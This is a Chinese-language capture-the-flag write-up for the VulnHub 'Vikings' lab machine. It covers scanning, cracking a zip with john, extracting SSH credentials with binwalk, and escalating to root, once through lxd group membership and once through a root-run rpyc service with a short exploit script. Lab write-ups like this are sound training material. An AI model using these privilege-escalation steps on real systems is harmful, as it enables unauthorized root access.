---
date: 2025-01-27T12:37:13+08:00
title : 'VulnHub-Vikings'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sVC -O 192.168.1.44 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 59:d4:c0:fd:62:45:97:83:15:c0:15:b2:ac:25:60:99 (RSA)
|   256 7e:37:f0:11:63:80:15:a3:d3:9d:43:c6:09:be:fb:da (ECDSA)
|_  256 52:e9:4f:71:bc:14:dc:00:34:f2:a7:b3:58:b5:0d:ce (ED25519)
80/tcp open  http    Apache httpd 2.4.29
|_http-title: Index of /
| http-ls: Volume /
| SIZE  TIME              FILENAME
| -     2020-10-29 21:07  site/
|_
|_http-server-header: Apache/2.4.29 (Ubuntu)
MAC Address: 08:00:27:A7:93:A6 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Linux 4.15 - 5.19 (97%), Linux 4.19 (97%), Linux 5.0 - 5.14 (97%), OpenWrt 21.02 (Linux 5.4) (97%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (97%), Linux 6.0 (94%), Linux 5.4 - 5.10 (91%), Linux 2.6.32 (91%), Linux 2.6.32 - 3.13 (91%), Linux 3.10 - 4.11 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: Host: 127.0.0.1; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

![截图 1](assets/001.png)

![截图 2](assets/002.png)

```text
$ curl http://192.168.1.44/site/war.txt
/war-is-over
```

![截图 3](assets/003.png)

可以猜到这应该是 base64 编码

```text
$ curl -L http://192.168.1.44/site/war-is-over | base64 -d > file
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100   323  100   323    0     0  12009      0 --:--:-- --:--:-- --:--:-- 12423
100 1837k  100 1837k    0     0  18062      0  0:01:44  0:01:44 --:--:-- 23970

$ file file
file: Zip archive data, at least v5.1 to extract, compression method=AES Encrypted

$ john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
ragnarok123      (file/king)
```

解压之后是一张图片

![截图 4](assets/004.png)

```text
$ binwalk king

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             JPEG image data, EXIF standard
12            0xC             TIFF image data, big-endian, offset of first image directory: 8
1429567       0x15D03F        Zip archive data, at least v2.0 to extract, compressed size: 53, uncompressed size: 92, name: user
1429740       0x15D0EC        End of Zip archive, footer length: 22

$ binwalk -e king
$ cd _king.extracted; cat user
//FamousBoatbuilder_floki@vikings
//f@m0usboatbuilde7

$ ssh floki@192.168.1.44
floki@192.168.1.44's password:f@m0usboatbuilde7
```

这里看到有 lxd 组，我们先直接提权

```text
floki@vikings:~$ id
uid=1000(floki) gid=1000(floki) groups=1000(floki),4(adm),24(cdrom),30(dip),46(plugdev),108(lxd)

$ git clone https://github.com/saghul/lxd-alpine-builder.git
$ python -m http.server 80

floki@vikings:~$ wget http://192.168.1.32/alpine-v3.13-x86_64-20210218_0139.tar.gz
```

除了 IPv6 选择 none 之外都回车默认

否则会报 Error: Failed to create network 'lxdbr0': open /proc/sys/net/ipv6/conf/lxdbr0/autoconf: no such file or directory 的错

```text
floki@vikings:~$ lxd init
...
What IPv6 address should be used? (CIDR subnet notation, “auto” or “none”) [default=auto]: none
...

floki@vikings:~$ lxc image import alpine-v3.13-x86_64-20210218_0139.tar.gz --alias image_name
If this is your first time running LXD on this machine, you should also run: lxd init
To start your first container, try: lxc launch ubuntu:18.04

Image imported with fingerprint: cd73881adaac667ca3529972c7b380af240a9e3b09730f8

floki@vikings:~$ lxc init image_name ignite -c security.privileged=true
Creating ignite
floki@vikings:~$ lxc config device add ignite mydevice disk source=/ path=/mnt/root recursive=true
Device mydevice added to ignite
floki@vikings:~$ lxc start ignite
floki@vikings:~$ lxc exec ignite /bin/sh
~ # chroot /mnt/root
root@ignite:~# id
uid=0(root) gid=0(root) groups=0(root)

root@ignite:/home/ragnar# cat user.txt
4bf930187d0149a9e4374a4e823f867d

root@ignite:~# cat root.txt
f0b98d4387ff6da77317e582da98bf31
```

之后的一个方法涉及数学，不看就算了。

```text
floki@vikings:~$ cat boat
#Printable chars are your ally.
#num = 29th prime-number.
collatz-conjecture(num)

#可打印字符是您的盟友。
#num = 第 29 个素数。
collat​​z-conjecture(num)

floki@vikings:~$ cat readme.txt
_______________________________________________________________________Floki-Creation____________________________________________________________________________________________________


I am the famous boat builder Floki. We raided Paris this with our all might yet we failed. We don't know where Ragnar is after the war. He is in so grief right now. I want to apologise to him.
Because it was I who was leading all the Vikings. I need to find him. He can be anywhere.
I need to create this `boat` to find Ragnar
____________________________________________________________________________________Floki-Creation__________________________________________________________________________________________________
```

我是著名的造船师 Floki。我们用尽全力袭击了巴黎，但失败了。我们不知道拉格纳在战后身在何处。他现在非常悲痛。我想向他道歉。

因为是我领导了所有的维京人。我需要找到他。他可能在任何地方。

我需要制造这艘“船”来找到 Ragnar

boat 文件中说的是 考拉兹猜想，说的是对于每一个正整数，如果它是奇数，则对它乘3再加1，如果它是偶数，则对它除以2，如此循环，最终都能够得到1。

如n = 6，根据上述数式，得出 6→3→10→5→16→8→4→2→1。

boat 中的意思是求第 29 个素数的 collatz-conjecture 结果，网上差的结果是 29th Prime Number = 109 。

去网上找一个脚本

```text
$ cat collatz.py
def collatz(x):
        result = [109]
        while x != 1:
                if x % 2 == 1:
                        x = (3 * x) + 1
                else:
                        x = (x / 2)
                if x <= 255:
                        result.append(int(x))
        return result

print(collatz(109))

$ python collatz.py
[109, 164, 82, 41, 124, 62, 31, 94, 47, 142, 71, 214, 107, 161, 242, 121, 182, 91, 137, 206, 103, 155, 233, 175, 167, 251, 244, 122, 61, 184, 92, 46, 23, 70, 35, 106, 53, 160, 80, 40, 20, 10, 5, 16, 8, 4, 2, 1]

Decimal -> Strings -> Find/Replace
```

![截图 5](assets/005.png)

```text
mR)|>^/Gky[gz=\.F#j5P(

ragnar@vikings:~$ cat user.txt
4bf930187d0149a9e4374a4e823f867d

ragnar@vikings:~$ cat .profile
...
sudo python3 /usr/local/bin/rpyc_classic.py
...

ragnar@vikings:~$ netstat -lntp
...
tcp        0      0 127.0.0.1:43033         0.0.0.0:*               LISTEN      -
```

rpyc_classic.py 是不安全的

```text
ragnar@vikings:~$ cat getroot.py
import rpyc
def getshell():
    import os
    os.system("sudo usermod -a -G sudo ragnar")
conn = rpyc.classic.connect("localhost")
fn = conn.teleport(getshell)
fn()

ragnar@vikings:~$ python3 getroot.py
```

再次登录之后

```text
ragnar@vikings:~$ sudo -l
Matching Defaults entries for ragnar on vikings:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User ragnar may run the following commands on vikings:
    (ALL : ALL) ALL
ragnar@vikings:~$ sudo su

root@vikings:/home/ragnar# cat user.txt
4bf930187d0149a9e4374a4e823f867d

root@vikings:~# cat root.txt
f0b98d4387ff6da77317e582da98bf31
```
